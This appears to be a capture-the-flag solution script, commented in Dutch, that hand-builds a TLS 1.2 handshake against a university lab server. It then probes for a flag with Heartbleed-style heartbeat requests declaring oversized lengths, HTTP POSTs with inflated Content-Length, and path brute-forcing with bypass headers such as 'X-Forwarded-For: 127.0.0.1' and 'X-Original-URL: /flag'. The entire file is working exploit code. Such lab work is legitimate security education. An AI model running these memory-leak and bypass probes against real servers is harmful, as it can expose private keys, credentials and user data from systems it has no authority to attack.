#!/usr/bin/env python3
"""
Test 1: dump volledige ServerHello, zoek cns{ in alle bytes
Test 2: HTTP POST met Content-Length > body (Heartbleed op HTTP-niveau)
Test 3: HTTP GET met speciale headers / paths
Test 4: Heartbeat met specifieke payloads (cns{, flag, ...)
"""
import hashlib, hmac, os, re, socket, struct, time
from cryptography import x509
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

HOST = "cns-test.idlab.uantwerpen.be"
PORT = 50021


def prf_sha384(secret, label, seed, length):
    out = bytearray()
    a = label + seed
    while len(out) < length:
        a = hmac.new(secret, a, hashlib.sha384).digest()
        out.extend(hmac.new(secret, a + label + seed, hashlib.sha384).digest())
    return bytes(out[:length])


def encrypt_gcm_record(ct, pt, wk, iv, seq):
    en = struct.pack(">Q", seq)
    aad = en + bytes([ct, 0x03, 0x03]) + struct.pack(">H", len(pt))
    payload = en + AESGCM(wk).encrypt(iv + en, pt, aad)
    return bytes([ct, 0x03, 0x03]) + struct.pack(">H", len(payload)) + payload


def decrypt_gcm_record(ct, pl, wk, iv, seq):
    en = pl[:8]; c = pl[8:]
    aad = struct.pack(">Q", seq) + bytes([ct, 0x03, 0x03]) + struct.pack(">H", len(c) - 16)
    return AESGCM(wk).decrypt(iv + en, c, aad)


def extract_rsa_pubkey(cert_data):
    p = 7
    clen = int.from_bytes(cert_data[p:p+3], "big")
    return x509.load_der_x509_certificate(cert_data[p+3:p+3+clen]).public_key()


def build_client_hello(hostname, cr):
    suites = b"\x00\x9d"
    cs = struct.pack(">H", len(suites)) + suites
    hb = b"\x00\x0f\x00\x01\x01"
    h = hostname.encode()
    entry = b"\x00" + struct.pack(">H", len(h)) + h
    lst = struct.pack(">H", len(entry)) + entry
    sni = b"\x00\x00" + struct.pack(">H", len(lst)) + lst
    exts = struct.pack(">H", len(hb + sni)) + hb + sni
    body = b"\x03\x03" + cr + b"\x00" + cs + b"\x01\x00" + exts
    hs = b"\x01" + struct.pack(">I", len(body))[1:] + body
    return b"\x16\x03\x03" + struct.pack(">H", len(hs)) + hs


def handshake(hostname=HOST, dump_server_hello=False):
    cr = os.urandom(32)
    tr = bytearray(); buf = bytearray()
    s = socket.create_connection((HOST, PORT), timeout=5.0)
    ch = build_client_hello(hostname, cr); tr.extend(ch[5:]); s.sendall(ch)
    sr = pk = None; done = False
    sh_raw = None
    while not done:
        c = s.recv(4096)
        if not c: raise ConnectionError("EOF pre-SHD")
        buf.extend(c)
        while len(buf) >= 5:
            ct = buf[0]; rl = struct.unpack(">H", buf[3:5])[0]
            if len(buf) < 5 + rl: break
            d = bytes(buf[5:5+rl]); del buf[:5+rl]
            if ct == 0x16:
                tr.extend(d); p = 0
                while p + 4 <= len(d):
                    ht = d[p]; hl = int.from_bytes(d[p+1:p+4], "big")
                    if ht == 0x02:
                        sr = d[p+4:p+4+hl][2:34]
                        sh_raw = d[p+4:p+4+hl]
                        if dump_server_hello:
                            print(f"  ServerHello raw ({len(sh_raw)} bytes):")
                            print(f"  {sh_raw.hex()}")
                            m = re.search(rb"cns\{[^}]+\}", sh_raw)
                            if m: print(f"  🚩 FLAG in ServerHello: {m.group(0).decode()}")
                            runs = re.findall(rb"[ -~]{6,}", sh_raw)
                            if runs: print(f"  ascii: {[r.decode() for r in runs]}")
                    elif ht == 0x0B: pk = extract_rsa_pubkey(d[p:p+4+hl])
                    elif ht == 0x0E: done = True
                    p += 4 + hl
            elif ct == 0x15:
                raise ConnectionError(f"Alert: {d.hex()}")
    pms = b"\x03\x03" + os.urandom(46)
    enc = pk.encrypt(pms, padding.PKCS1v15())
    cke = b"\x10" + struct.pack(">I", len(enc) + 2)[1:] + struct.pack(">H", len(enc)) + enc
    cke_rec = b"\x16\x03\x03" + struct.pack(">H", len(cke)) + cke
    tr.extend(cke)
    m = prf_sha384(pms, b"master secret", cr + sr, 48)
    kb = prf_sha384(m, b"key expansion", sr + cr, 72)
    cwk, swk = kb[0:32], kb[32:64]
    cwiv, swiv = kb[64:68], kb[68:72]
    txh = hashlib.sha384(bytes(tr)).digest()
    vd = prf_sha384(m, b"client finished", txh, 12)
    fh = b"\x14" + struct.pack(">I", len(vd))[1:] + vd
    ccs = b"\x14\x03\x03\x00\x01\x01"
    seq = 0
    fin = encrypt_gcm_record(0x16, fh, cwk, cwiv, seq); seq += 1
    s.sendall(cke_rec + ccs + fin)
    state = {"cwk": cwk, "swk": swk, "cwiv": cwiv, "swiv": swiv,
             "cseq": seq, "sseq": 0, "buf": buf}
    return s, state, sr


def read_all(s, state, timeout=2.0):
    records = []
    s.settimeout(timeout)
    active = False
    while True:
        try:
            c = s.recv(4096)
        except socket.timeout:
            break
        if not c: break
        state["buf"].extend(c)
        while len(state["buf"]) >= 5:
            ct = state["buf"][0]
            rl = struct.unpack(">H", state["buf"][3:5])[0]
            if len(state["buf"]) < 5 + rl: break
            d = bytes(state["buf"][5:5+rl]); del state["buf"][:5+rl]
            if ct == 0x14: active = True; state["sseq"] = 0; continue
            if active:
                try:
                    pl = decrypt_gcm_record(ct, d, state["swk"], state["swiv"], state["sseq"])
                    state["sseq"] += 1
                    records.append((ct, pl))
                except Exception:
                    records.append((f"err_{ct}", b""))
    return records


# ======================================================================
# TEST 1: volledige ServerHello dump
# ======================================================================
print("=== TEST 1: volledige ServerHello ===")
s, state, sr = handshake(dump_server_hello=True)
s.close()

# ======================================================================
# TEST 2: HTTP POST met Content-Length > body
# ======================================================================
print("\n=== TEST 2: HTTP POST met gemanipuleerde Content-Length ===")
for cl in (100, 1000, 10000):
    print(f"\n  --- POST /flag Content-Length={cl}, body=1 byte ---")
    try:
        s, state, sr = handshake()
        body = b"A"
        req = (f"POST /flag HTTP/1.1\r\n"
               f"Host: {HOST}\r\n"
               f"Content-Length: {cl}\r\n"
               f"Connection: close\r\n\r\n").encode() + body
        rec = encrypt_gcm_record(0x17, req, state["cwk"], state["cwiv"], state["cseq"])
        state["cseq"] += 1
        s.sendall(rec)
        records = read_all(s, state, timeout=3.0)
        s.close()
        for ct, pl in records:
            if isinstance(ct, int) and ct == 0x17:
                print(f"    resp len={len(pl)} hex[:80]={pl[:80].hex()}")
                m = re.search(rb"cns\{[^}]+\}", pl)
                if m: print(f"    🚩 FLAG: {m.group(0).decode()}")
    except Exception as e:
        print(f"    Fout: {e}")

# ======================================================================
# TEST 3: HTTP GET met extra headers / paths
# ======================================================================
print("\n=== TEST 3: HTTP GET varianten ===")
paths = ["/flag", "/heartbleed", "/heartbeat", "/debug", "/status", "/info",
         "/cns", "/.well-known/flag", "/admin/flag", "/secret/flag"]
headers_variants = [
    "X-Flag: 1",
    "X-Forwarded-For: 127.0.0.1",
    "X-Original-URL: /flag",
    "X-Rewrite-URL: /flag",
]
for path in paths:
    for extra_hdr in ["", *headers_variants]:
        try:
            s, state, sr = handshake()
            req = (f"GET {path} HTTP/1.1\r\n"
                   f"Host: {HOST}\r\n"
                   f"{extra_hdr}\r\n"
                   f"Connection: close\r\n\r\n").encode()
            if extra_hdr: req = req.replace(b"\r\n\r\n", b"\r\n\r\n", 1)
            rec = encrypt_gcm_record(0x17, req, state["cwk"], state["cwiv"], state["cseq"])
            state["cseq"] += 1
            s.sendall(rec)
            records = read_all(s, state, timeout=2.0)
            s.close()
            for ct, pl in records:
                if isinstance(ct, int) and ct == 0x17:
                    # Bij echo: pl == req. Anders: echte response!
                    if pl != req:
                        print(f"  {path} [{extra_hdr}] → ANDERS dan echo! len={len(pl)}")
                        print(f"    {pl[:300]}")
                        m = re.search(rb"cns\{[^}]+\}", pl)
                        if m: print(f"    🚩 FLAG: {m.group(0).decode()}")
        except Exception as e:
            pass
print("  (als niets geprint: alle responses waren echo)")

# ======================================================================
# TEST 4: Heartbeat met specifieke payloads
# ======================================================================
print("\n=== TEST 4: Heartbeat met speciale payloads ===")
payloads = [b"cns{", b"flag", b"heartbeat", b"admin", b"secret", b"\x00"*16]
for pl in payloads:
    for dlen in (84, 64, 32, 16):
        try:
            s, state, sr = handshake()
            hb_plain = b"\x01" + struct.pack(">H", dlen) + pl + b"\x00"*16
            rec = encrypt_gcm_record(0x18, hb_plain, state["cwk"], state["cwiv"], state["cseq"])
            state["cseq"] += 1
            s.sendall(rec)
            records = read_all(s, state, timeout=2.0)
            s.close()
            for ct, p2 in records:
                if isinstance(ct, int) and ct == 0x18:
                    m = re.search(rb"cns\{[^}]+\}", p2)
                    if m: print(f"  🚩 FLAG (payload={pl[:10]}, dlen={dlen}): {m.group(0).decode()}")
        except Exception:
            pass

print("\nKlaar.")